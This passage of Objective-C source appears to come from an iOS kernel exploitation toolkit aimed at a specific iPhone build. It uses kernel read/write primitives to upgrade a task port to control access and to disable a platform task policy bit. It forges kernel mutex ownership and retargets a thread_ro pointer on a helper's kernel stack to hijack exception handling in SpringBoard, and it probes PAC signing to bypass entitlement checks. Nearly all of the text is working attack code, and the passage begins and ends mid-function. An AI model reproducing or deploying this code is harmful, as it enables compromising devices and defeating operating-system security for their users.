            RCRead64(selfPort, &selfWord, &operationError,
                     @"self task port io_bits") &&
            RCRead64(selfPort + o->ipc_port_kobject, &rawSelfKobject,
                     &operationError, @"self task port ip_kobject") &&
            RCRead64(targetPort, &targetWord, &operationError,
                     @"target task port io_bits") &&
            RCRead64(targetPort + o->ipc_port_kobject,
                     &rawTargetKobject, &operationError,
                     @"target task port ip_kobject");
    }
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task-port type snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(123,
            @"task-port type snapshot failed");
        return NO;
    }

    uint64_t selfKobject = RCPointerForAccess(rawSelfKobject);
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    uint8_t selfType = (uint8_t)selfWord;
    uint8_t targetType = (uint8_t)targetWord;
    RCLog(logger,
        @"RC DUO TASK_PORT type_snapshot self_entry=0x%016llx self_port=0x%016llx self_type=%u self_kobject=0x%016llx target_entry=0x%016llx target_port=0x%016llx target_type=%u target_kobject=0x%016llx",
        selfEntry, selfPort, selfType, selfKobject, targetEntry,
        targetPort, targetType, targetKobject);
    if (selfType != 17 || selfKobject != selfTask ||
        targetKobject != targetTask ||
        (targetType != 17 && targetType != 18 && targetType != 19 &&
         targetType != 20)) {
        if (error) *error = RCError(124,
            @"task-port object identity or kobject type did not match");
        return NO;
    }
    if (targetType == 17) {
        RCLog(logger,
            @"RC DUO TASK_PORT type_upgrade skipped=already-control");
        return YES;
    }

    uint64_t upgradedWord = (targetWord & ~UINT64_C(0xff)) |
        UINT64_C(17);
    if (wordAddressOut) *wordAddressOut = targetPort;
    if (originalWordOut) *originalWordOut = targetWord;
    if (!RCWrite64(targetPort, upgradedWord, &operationError,
                   @"task-port inspect-to-control type")) {
        if (error) *error = operationError;
        return NO;
    }
    if (mutatedOut) *mutatedOut = YES;
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"task-port-type-upgrade")) {
        if (error) *error = operationError;
        return NO;
    }

    uint64_t readback = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port type readback")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readbackOK = RCRead64(targetPort, &readback, &operationError,
                               @"task-port upgraded io_bits");
    endError = nil;
    ended = RCReadSessionEnd(&endError, @"task-port type readback");
    if (!ended && !operationError) operationError = endError;
    RCLog(logger,
        @"RC DUO TASK_PORT type_upgrade address=0x%016llx original=0x%016llx upgraded=0x%016llx readback=0x%016llx from=%u to=%u",
        targetPort, targetWord, upgradedWord, readback, targetType,
        (unsigned)(uint8_t)readback);
    if (!readbackOK || !ended || readback != upgradedWord) {
        if (error) *error = operationError ?: RCError(125,
            @"task-port control type did not verify");
        return NO;
    }
    return YES;
}

static BOOL RCDisablePlatformTaskPolicy(
    uint64_t slide, uint64_t *wordAddressOut,
    uint64_t *originalWordOut, BOOL *mutatedOut,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (wordAddressOut) *wordAddressOut = 0;
    if (originalWordOut) *originalWordOut = 0;
    if (mutatedOut) *mutatedOut = NO;

    if (o->platform_task_policy == 0) {
        RCLog(logger,
            @"RC DUO TASK_PORT policy_bypass skipped=unresolved");
        return YES;
    }

    uint64_t policy = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task policy snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK = RCReadPointer(
        o->platform_task_policy + slide, &policy, &operationError,
        @"platform task policy pointer");
    uint64_t wordAddress = policy & ~UINT64_C(7);
    unsigned shift = (unsigned)(policy & 7) * 8U;
    uint64_t policyBit = UINT64_C(1) << shift;
    uint64_t originalWord = 0;
    if (readOK) {
        readOK = RCRead64(wordAddress, &originalWord, &operationError,
                          @"platform task policy word");
    }
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task policy snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(126,
            @"task policy snapshot failed");
        return NO;
    }

    RCLog(logger,
        @"RC DUO TASK_PORT policy_snapshot pointer=0x%016llx word_address=0x%016llx word=0x%016llx bit=0x%016llx",
        policy, wordAddress, originalWord, policyBit);
    if (originalWord & policyBit) {
        RCLog(logger,
            @"RC DUO TASK_PORT policy_bypass skipped=already-disabled");
        return YES;
    }

    uint64_t bypassWord = originalWord | policyBit;
    if (wordAddressOut) *wordAddressOut = wordAddress;
    if (originalWordOut) *originalWordOut = originalWord;
    if (!RCWrite64(wordAddress, bypassWord, &operationError,
                   @"platform task policy bypass")) {
        if (error) *error = operationError;
        return NO;
    }
    if (mutatedOut) *mutatedOut = YES;
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"platform-task-policy-bypass")) {
        if (error) *error = operationError;
        return NO;
    }

    uint64_t readback = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task policy readback")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readbackOK = RCRead64(wordAddress, &readback, &operationError,
                               @"platform task policy readback");
    endError = nil;
    ended = RCReadSessionEnd(&endError, @"task policy readback");
    if (!ended && !operationError) operationError = endError;
    RCLog(logger,
        @"RC DUO TASK_PORT policy_bypass address=0x%016llx original=0x%016llx bypass=0x%016llx readback=0x%016llx",
        wordAddress, originalWord, bypassWord, readback);
    if (!readbackOK || !ended || readback != bypassWord) {
        if (error) *error = operationError ?: RCError(128,
            @"platform task policy bypass did not verify");
        return NO;
    }
    return YES;
}

static uint64_t RCLocalXPACD(uint64_t value) {
    __asm__ volatile("xpacd %0" : "+r"(value));
    return value;
}

static uint64_t RCLocalPACDA(uint64_t value, uint64_t modifier) {
    __asm__ volatile("pacda %0, %1" : "+r"(value) : "r"(modifier));
    return value;
}

BOOL krw_duo_ipc_pac_compare(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(74, @"Duo KRW is not ready");
        return NO;
    }
    KRWInfo info = krw_info();
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead)) {
        if (error) *error = RCError(3, @"mapped kernel read unavailable");
        return NO;
    }
    uint64_t proc = 0;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &proc, error))
        return NO;
    uint64_t task = proc + kKRWDuoRemoteCallOffsetsCurrent.proc_task;
    mach_port_t selfMach = mach_thread_self();
    uint64_t entry = 0, rawPort = 0;
    BOOL found = RCReadPortEntry(task, selfMach, &entry, &rawPort, error);
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if (!found) return NO;

    // The exact kernel signs ie_object with a modifier formed from the
    // entry address and discriminator 0xF444 (0xfffffe000ab96050), and
    // authenticates it at 0xfffffe000ab98158.
    uint64_t modifier = (entry & UINT64_C(0x0000ffffffffffff)) |
                        UINT64_C(0xf444000000000000);
    uint64_t canonical = RCPointerForAccess(rawPort);
    uint64_t stripped = RCLocalXPACD(rawPort);
    uint64_t signedCanonical = RCLocalPACDA(canonical, modifier);
    uint64_t signedStripped = RCLocalPACDA(stripped, modifier);
    uint64_t control = RCLocalPACDA(UINT64_C(0x401), modifier);
    RCLog(logger,
          @"RC DUO PACDA_COMPARE entry=0x%016llx raw=0x%016llx canonical=0x%016llx xpacd=0x%016llx signed_canonical=0x%016llx signed_xpacd=0x%016llx control=0x%016llx match=%d",
          entry, rawPort, canonical, stripped, signedCanonical,
          signedStripped, control,
          signedCanonical == rawPort || signedStripped == rawPort);
    return YES;
}

static uint64_t RCBlendDiscriminator(uint32_t flags,
                                     uint64_t discriminator);

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread,
                             RCDuoThreadState *state, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t options = 0;
    if (!RCReadSessionBegin(error, @"helper options")) return NO;
    BOOL optionsRead = RCRead64(kernelThread + o->thread_options, &options,
                                error, @"helper thread options");
    NSError *sessionError = nil;
    BOOL sessionEnded = RCReadSessionEnd(&sessionError, @"helper options");
    if (!optionsRead) return NO;
    if (!sessionEnded) {
        if (error) *error = sessionError;
        return NO;
    }
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + o->thread_options, marked, error,
                   @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64,
        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError *restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + o->thread_options, options,
                              &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

/*
 * exception_deliver() marks the target TH_IN_MACH_EXCEPTION before invoking a
 * state-style handler.  On 24A94425, thread_set_state_allowed() applies the
 * cross-process entitlement policy only while that bit is set.  Clearing it
 * immediately before the reply takes the normal no-entitlement exception
 * return path, where XNU authenticates the supplied user pointers and signs
 * the resulting arm_saved_state itself.  exception_deliver() clears the same
 * bit again after the reply, so restoring the pre-exception options qword is
 * also the kernel's eventual steady state.
 *
 * The exact branch was verified in the iPhone19,4 / 24A94425 kernel at
 * 0xfffffe000ac6149c..0xfffffe000ac614a4.  Keep the write last, drain the
 * carrier, and reply immediately; no target state read is needed here.
 */
static BOOL RCPrepareCrossProcessExceptionReply(
    uint64_t kernelThread, uint64_t originalOptions,
    NSString *phase, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (originalOptions & RCThreadInMachException) {
        if (error) *error = RCError(109,
            @"target was already handling a Mach exception before arming");
        return NO;
    }
    if (!RCWrite64(kernelThread + o->thread_options, originalOptions,
                   error, [phase stringByAppendingString:
                       @" TH_IN_MACH_EXCEPTION clear"]) ||
        !RCQuiesceTransport(180000, logger, error,
                            [@"state-reply-" stringByAppendingString:phase])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_REPLY phase=%@ policy=mach-exception-bit-clear options=0x%016llx",
        phase, originalOptions);
    return YES;
}

/*
 * Kolbicz Cyanide's TRO dance, specialized for iPhone19,4 / 24A94425.
 * XNU signs the exception-action pointer for the real thread; we never copy
 * the PAC-bound pointer between thread_ro allocations.
 */
static BOOL RCSetExceptionPortWithTRODance(
    uint64_t selfTask, uint64_t targetTask,
    uint64_t targetThread, uint64_t targetTro, uint32_t targetCtid,
    mach_port_t dummyThreadMach, uint64_t dummyThread, uint64_t dummyTro,
    exception_mask_t masks, mach_port_t exceptionPort,
    exception_behavior_t behavior, thread_state_flavor_t flavor,
    const RCDuoTROPostWakePlan *postWake,
    BOOL *actionsMayBeInstalled, BOOL *dummyMutexSafe,
    BOOL *helperReleased,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    pthread_t helperPthread = NULL;
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t helperThread = 0;
    pthread_t wakePthread = NULL;
    mach_port_t wakeMach = MACH_PORT_NULL;
    uint64_t wakeThread = 0;
    RCDuoMutexWakeContext *wakeContext = NULL;
    uint32_t ownerCtid = 0;
    BOOL helperResumed = NO;
    BOOL wakeThreadReleased = NO;
    BOOL dummyLocked = NO;
    BOOL readSessionOpen = NO;
    BOOL success = NO;

    if (actionsMayBeInstalled) *actionsMayBeInstalled = NO;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    if (helperReleased) *helperReleased = NO;

    void *setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!setPorts) {
        if (error) *error = RCError(47,
            @"missing thread_set_exception_ports symbol");
        goto cleanup;
    }
    atomic_store_explicit(&gRCDuoHelperExited, 0, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperResult, KERN_FAILURE,
                          memory_order_relaxed);
    int createError = pthread_create_suspended_np(
        &helperPthread, NULL, (void *(*)(void *))setPorts, NULL);
    if (createError != 0 || !helperPthread) {
        if (error) *error = RCError(48, [NSString stringWithFormat:
            @"TRO helper pthread_create_suspended_np failed: %d",
            createError]);
        goto cleanup;
    }
    helperMach = pthread_mach_thread_np(helperPthread);
    if (!MACH_PORT_VALID(helperMach) ||
        !RCReadSessionBegin(error, @"TRO helper resolution")) {
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread, error))
        goto cleanup;
    if (!RCReadSessionEnd(error, @"TRO helper resolution")) goto cleanup;
    readSessionOpen = NO;
    uint64_t dummyMutex = 0;

    RCDuoThreadState state = {0};
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(helperMach, ARM_THREAD_STATE64,
        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"TRO helper thread_get_state failed: 0x%x", kr]);
        goto cleanup;
    }
    // arm_thread_state64_set_*_fptr applies the state flag's user
    // diversifier and authenticates the source function pointer before
    // resigning it for the thread state. The old hand-built modifier did
    // neither: run 46 died at the helper PC with CODESIGNING Invalid Page.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    arm_thread_state64_set_pc_fptr(signedState, setPorts);
    arm_thread_state64_set_lr_fptr(signedState,
        (void (*)(void *))RCDuoHelperExitTrampoline);
    memcpy(&state, &signedState, sizeof(state));
    state.x[0] = dummyThreadMach;
    state.x[1] = masks;
    state.x[2] = exceptionPort;
    state.x[3] = behavior;
    state.x[4] = flavor;
    if (!RCSetThreadState(helperMach, helperThread, &state, error)) {
        goto cleanup;
    }
    RCLog(logger, @"RC DUO ARM HELPER prepared=0x%016llx dummy=0x%016llx",
          helperThread, dummyThread);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-helper-call-preflight"]) {
        // Exercise the signed helper invocation without forging a mutex
        // owner. This distinguishes a quick Mach return from a bad stack
        // offset in the later parked-helper test.
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(81, [NSString stringWithFormat:
                @"helper preflight resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        for (unsigned tick = 0; tick < 500; ++tick) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        RCLog(logger,
            @"RC DUO HELPER_CALL_PREFLIGHT exited=%d result=0x%x",
            helperExited, helperResult);
        success = helperExited && helperResult == KERN_SUCCESS;
        if (!success && error) *error = RCError(82,
            @"signed helper call did not return KERN_SUCCESS");
        goto cleanup;
    }
    wakeContext = calloc(1, sizeof(*wakeContext));
    if (!wakeContext) {
        if (error) *error = RCError(49,
            @"could not allocate dedicated mutex wake context");
        goto cleanup;
    }
    wakeContext->dummyThread = dummyThreadMach;
    wakeContext->exceptionPort = exceptionPort;
    int wakeCreateError = pthread_create(
        &wakePthread, NULL, RCDuoMutexWakeThread, wakeContext);
    if (wakeCreateError != 0 || !wakePthread) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dedicated mutex wake pthread_create failed: %d",
            wakeCreateError]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wakeContext->phase,
                                 memory_order_acquire) ==
            RCDuoMutexWakeReady) break;
        usleep(10000);
    }
    wakeMach = atomic_load_explicit(&wakeContext->threadPort,
                                    memory_order_acquire);
    if (!MACH_PORT_VALID(wakeMach) ||
        atomic_load_explicit(&wakeContext->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady ||
        !RCReadSessionBegin(error, @"TRO wake resolution")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, wakeMach, &wakeThread, error) ||
        !RCRead32(wakeThread + o->thread_ctid, &ownerCtid, error,
                  @"dedicated mutex-wake owner ctid") ||
        !RCRead64(dummyThread + o->thread_mutex_lck_mtx_data,
                  &dummyMutex, error, @"initial dummy TRO mutex")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (!RCReadSessionEnd(error, @"TRO wake resolution")) goto cleanup;
    readSessionOpen = NO;
    if (ownerCtid == 0 || ownerCtid >= UINT32_C(0x40000000)) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"wake owner CTID 0x%x does not satisfy max-store ordering",
            ownerCtid]);
        goto cleanup;
    }
    if (dummyMutex != 0) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dummy TRO mutex was not initially clear: 0x%016llx",
            dummyMutex]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO ARM owner=dedicated-wake-thread thread=0x%016llx ctid=0x%x rpc_thread_separated=1",
        wakeThread, ownerCtid);
    // Once the owner field may have changed, no Mach operation may target the
    // dummy until the ownerless handoff has been proved by readback. The
    // dedicated wake owner remains in a syscall-free user loop while the
    // controller receives the worker completion, then that same owner issues
    // the real lock/unlock wake. Run 64 proved that the receiving controller
    // thread itself cannot safely be the forged owner.
    if (dummyMutexSafe) *dummyMutexSafe = NO;
    RCLog(logger,
        @"RC DUO IO phase=owner-store state=begin address=0x%016llx owner=0x%x",
        dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid);
    if (gRCDuoWorkerIO) {
        // The controller may be unable to issue a socket request while its
        // helper owns this lock. Queue every dependent read and write first.
        RCDuoTROPlan plan = {
            .helperThread = helperThread,
            .dummyThread = dummyThread,
            .dummyTro = dummyTro,
            .targetTro = targetTro,
            .masks = masks,
            .dummyMutex = dummyThread + o->thread_mutex_lck_mtx_data,
            .ownerCtid = ownerCtid,
            .behavior = behavior,
            .flavor = flavor,
        };
        if (postWake) plan.postWake = *postWake;
        if (!RCDuoWorkerIOTROBegin(gRCDuoWorkerIO, &plan, error))
            goto cleanup;
        RCLog(logger, @"RC DUO IO phase=owner-store state=done mode=queued-worker");
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(50, [NSString stringWithFormat:
                @"TRO helper thread_resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        RCLog(logger, @"RC DUO ARM helper_resumed=1");
        RCDuoTROResult workerResult = {0};
        RCLog(logger, @"RC DUO ARM worker_finish state=begin");
        BOOL scriptPassed = RCDuoWorkerIOTROFinish(
            gRCDuoWorkerIO, &workerResult, error);
        BOOL ownerless = (workerResult.flags & RCDuoTROResultOwnerless) != 0;
        BOOL quiesced = (workerResult.flags & RCDuoTROResultQuiesced) != 0;
        if (!ownerless || !quiesced) goto cleanup;
        if (dummyMutexSafe) *dummyMutexSafe = YES;
        if (actionsMayBeInstalled)
            *actionsMayBeInstalled =
                (workerResult.flags & RCDuoTROResultRetargetAttempted) != 0;
        RCLog(logger,
            @"RC DUO ARM method=queued-worker-tro script_pass=%d flags=0x%x sp=0x%016llx slot=0x%016llx mask=0x%016llx port=0x%x",
            scriptPassed, workerResult.flags,
            workerResult.kernelSP, workerResult.troSlot,
            workerResult.savedMask, exceptionPort);
        // Waking the dummy also releases a helper whose stack signature did
        // not match. Its exception action then stays on the owned dummy. The
        // dedicated thread must perform this operation because it is also the
        // forged owner recorded as the turnstile inheritor.
        if (!RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            if (dummyMutexSafe) *dummyMutexSafe = NO;
            goto cleanup;
        }
        unsigned waitTicks = 0;
        unsigned wakeRetries = 0;
        for (; waitTicks < 500; ++waitTicks) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            /* The exact ownerless store can land just before the blocked
             * helper finishes enqueuing on the mutex.  A successful first
             * zero-mask call then has no waiter to wake.  Once ownerless and
             * quiesced are proved above, repeat the same ordinary kernel
             * lock/unlock at one-second boundaries.  Never trigger the target
             * AST until the helper's real return trampoline reports success. */
            if (waitTicks != 0 && (waitTicks % 100) == 0 &&
                wakeRetries < 3) {
                ++wakeRetries;
                kern_return_t retryKR = thread_set_exception_ports(
                    dummyThreadMach, 0, exceptionPort, behavior, flavor);
                RCLog(logger,
                    @"RC DUO IO phase=helper-wake-retry attempt=%u result=0x%x",
                    wakeRetries, retryKR);
                if (retryKR != KERN_SUCCESS) break;
            }
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        if (!helperExited || helperResult != KERN_SUCCESS) {
            if (error) *error = RCError(54, [NSString stringWithFormat:
                @"queued TRO helper failed to return: exited=%d result=0x%x wake_retries=%u",
                helperExited, helperResult, wakeRetries]);
            goto cleanup;
        }
        if (!scriptPassed) {
            RCLog(logger,
                @"RC DUO ARM RECOVERED helper_result=0x0 phase=%u flags=0x%x",
                workerResult.phase, workerResult.flags);
            goto cleanup;
        }
        if (postWake &&
            !RCDuoWorkerIOTROTrigger(gRCDuoWorkerIO, error)) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO ARM COMPLETE helper_result=0x0 mode=queued-worker wait_ms=%u post_wake_triggered=%d",
            waitTicks * 10, postWake != NULL);
        success = YES;
        goto cleanup;
    }
    if (!RCWriteMonotonicMax64(
            dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid, error,
            @"dummy TRO lock owner")) goto cleanup;
    dummyLocked = YES;
    RCLog(logger, @"RC DUO IO phase=owner-store state=done");

    kr = thread_resume(helperMach);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(50, [NSString stringWithFormat:
            @"TRO helper thread_resume failed: 0x%x", kr]);
        goto cleanup;
    }
    helperResumed = YES;
    usleep(20000);

    uint64_t kstackAllocation = 0;
    uint64_t kernelSP = 0;
    uint64_t savedTro = 0;
    uint64_t savedMask = 0;
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=begin");
    if (!RCReadPointer(helperThread + o->thread_machine_kstackptr,
                       &kstackAllocation, error, @"TRO helper kstack") ||
        !RCRead64(kstackAllocation + o->arm_kernel_saved_state_sp,
                  &kernelSP, error, @"TRO helper saved SP") ||
        !RCIsKernelPointer(kernelSP)) {
        if (error && !*error) *error = RCError(51,
            @"TRO helper saved SP was not a kernel pointer");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=done");
    kernelSP = RCPointerForAccess(kernelSP);
    RCLog(logger, @"RC DUO ARM PARKED kstack=0x%016llx sp=0x%016llx",
          kstackAllocation, kernelSP);
    uint64_t troSlot = kernelSP + kDuoTROStackSlotFromKernelSP;
    uint64_t maskSlot = kernelSP + kDuoTROMaskFromKernelSP;
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=begin tro_slot=0x%016llx mask_slot=0x%016llx",
        troSlot, maskSlot);
    if (!RCRead64(troSlot, &savedTro, error, @"TRO helper saved X27") ||
        !RCRead64(maskSlot, &savedMask, error, @"TRO helper saved mask")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=done tro=0x%016llx mask=0x%llx",
        savedTro, savedMask);
    if (savedTro != dummyTro || savedMask != (uint64_t)masks) {
        if (error) *error = RCError(52, [NSString stringWithFormat:
            @"TRO stack signature mismatch: tro=0x%016llx mask=0x%llx",
            savedTro, savedMask]);
        goto cleanup;
    }
    // The target is SpringBoard's oldest/list-head thread and its TRO owner,
    // task, predecessor, CTID, PAC keys, and injection fields were snapshotted
    // before this helper was created.  Do not re-read target objects while the
    // dummy mutex is forged: one Duo qword read expands to dozens of ANE model
    // loads, and run 9's three-read recheck starved watchdogd for 94 seconds.
    // Cyanide likewise consumes the captured TRO without dereferencing it after
    // the helper is parked.
    RCLog(logger,
        @"RC DUO IO phase=target-recheck state=skipped reason=prevalidated-oldest ctid=0x%x",
        targetCtid);
    RCLog(logger,
        @"RC DUO IO phase=retarget-exact state=begin slot=0x%016llx from=0x%016llx to=0x%016llx",
        troSlot, savedTro, targetTro);
    if (actionsMayBeInstalled) *actionsMayBeInstalled = YES;
    // The helper cannot consume saved X27 while it is blocked on the forged
    // mutex.  An exact qword store is therefore safe here and removes the
    // allocator-address ordering lottery imposed by H18's max carrier.
    if (!RCWrite64(troSlot, targetTro, error,
                   @"TRO helper stack retarget")) goto cleanup;
    RCLog(logger, @"RC DUO IO phase=retarget-exact state=issued");
    uint64_t retargetedTro = 0;
    RCLog(logger, @"RC DUO IO phase=retarget-readback state=begin");
    if (!RCRead64(troSlot, &retargetedTro, error,
                  @"TRO helper stack retarget readback") ||
        retargetedTro != targetTro) {
        if (error && !*error) *error = RCError(53, [NSString stringWithFormat:
            @"TRO retarget readback mismatch: got=0x%016llx expected=0x%016llx",
            retargetedTro, targetTro]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=retarget-readback state=done value=0x%016llx",
        retargetedTro);
    success = YES;
    RCLog(logger,
        @"RC DUO ARM method=cyanide-tro slot=0x%016llx sp=0x%016llx mask=0x%llx port=0x%x",
        troSlot, kernelSP, (uint64_t)masks, exceptionPort);

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (!RCReadSessionEnd(&sessionError, @"TRO setup cleanup")) {
            success = NO;
            if (error && !*error) *error = sessionError;
        }
        readSessionOpen = NO;
    }
    if (dummyLocked) {
        NSError *unlockError = nil;
        uint64_t mutexAddress =
            dummyThread + o->thread_mutex_lck_mtx_data;
        uint64_t handoffValue = helperResumed
            ? UINT64_C(0x0000000040000000) : 0;
        BOOL handoffReady = YES;
        RCLog(logger,
            @"RC DUO IO phase=mutex-unlock state=begin address=0x%016llx",
            mutexAddress);
        if (helperResumed) {
            uint64_t liveMutex = 0;
            BOOL observedParkedState = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &liveMutex, &attemptError,
                             @"dummy TRO live mutex")) {
                    uint32_t state = (uint32_t)liveMutex;
                    uint32_t owner = state & UINT32_C(0x0fffffff);
                    uint32_t flags = state & UINT32_C(0xf0000000);
                    uint32_t tails = (uint32_t)(liveMutex >> 32);
                    if (owner == ownerCtid &&
                        flags == UINT32_C(0x40000000) && tails == 0) {
                        observedParkedState = YES;
                        unlockError = nil;
                        break;
                    }
                    unlockError = RCError(54, [NSString stringWithFormat:
                        @"dummy TRO mutex was not parked safely: value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        liveMutex, owner, flags, tails]);
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        attempt, liveMutex, owner, flags, tails);
                } else {
                    unlockError = attemptError;
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u error=%@",
                        attempt,
                        attemptError.localizedDescription ?: @"unknown");
                }
                usleep(20000);
            }
            if (!observedParkedState) {
                handoffReady = NO;
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=observed value=0x%016llx handoff=0x%016llx",
                    liveMutex, handoffValue);
            }
        }
        // The sleeping helper has set NEEDS_WAKEUP, so clearing its owner is a
        // numeric decrease and cannot use the H18 max carrier.  Cyanide uses a
        // 32-bit exact store here.  Our exact qword carrier transiently clears
        // the qword; it is used only after proving both MCS tails are zero and
        // while the sole helper is asleep on the turnstile.
        if (!handoffReady ||
            !RCWrite64(mutexAddress, handoffValue, &unlockError,
                       @"dummy TRO unlock")) {
            success = NO;
            handoffReady = NO;
            if (error && !*error) *error = unlockError;
        } else {
            uint64_t handoffReadback = 0;
            BOOL readbackMatches = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &handoffReadback, &attemptError,
                             @"dummy TRO unlock readback") &&
                    handoffReadback == handoffValue) {
                    readbackMatches = YES;
                    unlockError = nil;
                    break;
                }
                unlockError = attemptError ?: RCError(54,
                    [NSString stringWithFormat:
                        @"dummy TRO handoff readback mismatch: got=0x%016llx expected=0x%016llx",
                        handoffReadback, handoffValue]);
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock-readback state=retry attempt=%u value=0x%016llx error=%@",
                    attempt, handoffReadback,
                    unlockError.localizedDescription ?: @"unknown");
                usleep(20000);
            }
            if (!readbackMatches) {
                success = NO;
                if (error && !*error) *error = unlockError;
                handoffReady = NO;
            } else {
                if (dummyMutexSafe) *dummyMutexSafe = YES;
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=issued value=0x%016llx",
                    handoffReadback);
            }
        }
        if (helperResumed && handoffReady &&
            !RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            success = NO;
            if (dummyMutexSafe) *dummyMutexSafe = NO;
        }
        if (helperResumed && handoffReady) {
            RCLog(logger, @"RC DUO IO phase=helper-exit state=wait");
            unsigned waitTicks = 0;
            for (; waitTicks < 500; ++waitTicks) {
                if (atomic_load_explicit(&gRCDuoHelperExited,
